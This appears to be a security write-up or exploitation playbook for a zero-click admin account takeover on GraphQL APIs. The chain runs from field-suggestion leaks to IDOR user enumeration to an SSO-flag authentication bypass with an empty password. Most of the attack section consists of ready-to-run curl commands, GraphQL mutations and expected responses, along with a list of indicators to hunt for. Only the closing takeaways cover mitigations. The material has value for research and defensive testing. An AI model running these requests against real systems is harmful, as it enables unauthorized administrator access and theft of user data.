# Zero-Click Account Takeover: GraphQL Field Suggestion Leak → IDOR → SSO Auth Bypass

## Overview

Multi-stage zero-click chain via four compounding weaknesses: (1) GraphQL field suggestions leaking internal query/mutation names, (2) IDOR on user enumeration exposing admin emails/IDs, (3) SSO login parameter (`loggedSSO=true`) bypassing password validation despite schema marking password required, (4) privileged `loginAdmin` mutation returning high-privilege session token. No victim interaction needed.

## Indicators of Vulnerability

- GraphQL returns "Did you mean X?" suggestions for misspelled fields
- User/admin queries accept sequential numeric IDs without authz
- Login mutations accept SSO boolean param (`loggedSSO`, `ssoBypass`, `bypassAuth`)
- Schema marks `password` as `String!` (required) but resolver accepts empty when SSO flag set
- Distinct mutation for privileged/admin login (`loginAdmin`, `adminSignIn`)
- Introspection (`__schema`) enabled, exposes admin-specific mutations

## Exploitation Methodology

1. **Discover internal query names via field suggestions.** Send misspelled queries → engine returns suggestions revealing internal names invisible to docs/introspection-disabled APIs.
2. **Enumerate admin users via IDOR.** Use discovered query, iterate sequential IDs to retrieve user records (emails, roles). No authz check.
3. **Identify SSO bypass parameter.** Inspect schema (introspection/suggestions) for login mutations. Look for optional booleans referencing SSO/bypass on `loginAdmin`.
4. **Invoke admin login with empty password + `loggedSSO: true`.** Resolver skips password validation when SSO flag present. `String!` enforces presence not non-empty content — empty string satisfies type.
5. **Use returned token for admin session.**

## Example Requests and Responses

### Step 1 — Field Suggestion Leak

```bash
# Send a misspelled query to trigger GraphQL suggestions
curl -s -X POST https://api.target.example.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ userAdmi { id } }"}'
# Expected response fragment:
# "message": "Cannot query field \"userAdmi\" ... Did you mean \"userAdmin\"?"
```

```json
{
  "errors": [
    {
      "message": "Cannot query field \"userAdmi\" on type \"Query\". Did you mean \"userAdmin\"?",
      "locations": [{"line": 1, "column": 3}]
    }
  ]
}
```

### Step 2 — IDOR Admin User Enumeration

```bash
# Enumerate users with sequential IDs using a low-privilege token
curl -s -X POST https://api.target.example.com/graphql \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer <low-priv-token>" \
  -d '{"query":"{ userAdmin(id: 1) { id email role } }"}'
```

```json
{
  "data": {
    "userAdmin": {
      "id": 1,
      "email": "admin@target.example.com",
      "role": "ADMIN"
    }
  }
}
```

### Step 3 — SSO Auth Bypass on Admin Login Mutation

```graphql
# loginAdmin mutation — password field is String! (required) but accepts empty string
# loggedSSO: true causes the resolver to skip password validation
mutation {
  loginAdmin(
    email: "admin@target.example.com"
    password: ""        # empty string satisfies String! — presence-only enforcement
    loggedSSO: true     # SSO bypass flag — skips credential validation server-side
  ) {
    token
    user {
      id
      role
    }
  }
}
```

```bash
# Full curl command for the bypass
curl -s -X POST https://api.target.example.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"mutation { loginAdmin(email: \"admin@target.example.com\", password: \"\", loggedSSO: true) { token user { id role } } }"}'
```

```json
{
  "data": {
    "loginAdmin": {
      "token": "eyJ...<admin-jwt>",
      "user": {
        "id": 1,
        "role": "ADMIN"
      }
    }
  }
}
```

### Introspection Enumeration (when enabled)

```bash
# Enumerate all mutations to find admin-specific operations
curl -s -X POST https://api.target.example.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{ __schema { mutationType { fields { name args { name type { name kind ofType { name kind } } } } } } }"}'
# Look for: loginAdmin, adminSignIn, adminLogin, bypassLogin, ssoLogin
# Inspect args for boolean SSO/bypass parameters
```

## Validation and Impact Demonstration

- Confirm IDOR: retrieve users IDs 1–10, verify admin roles returned without privilege checks
- Confirm SSO bypass: invoke admin login with empty password + `loggedSSO: true` → valid admin token confirms
- Confirm impact: use token for privileged mutation (update role, read admin data)
- No victim interaction — fully automated zero-click

## Key Takeaways

- Field suggestions enabled by default in major implementations (Apollo Server, graphql-js, Strawberry); leak schema even when introspection disabled
- `String!` enforces field presence, not non-empty content — resolvers must validate non-empty for sensitive fields
- Dev-introduced SSO bypass params frequently left in production; enumerate optional booleans on login mutations
- IDOR on admin queries is separate, independent vulnerability amplifying impact via valid target emails
- Mitigations: disable field suggestions in production; non-empty password validation in resolver; authz middleware on all queries including admin; audit/remove debug SSO params before deployment
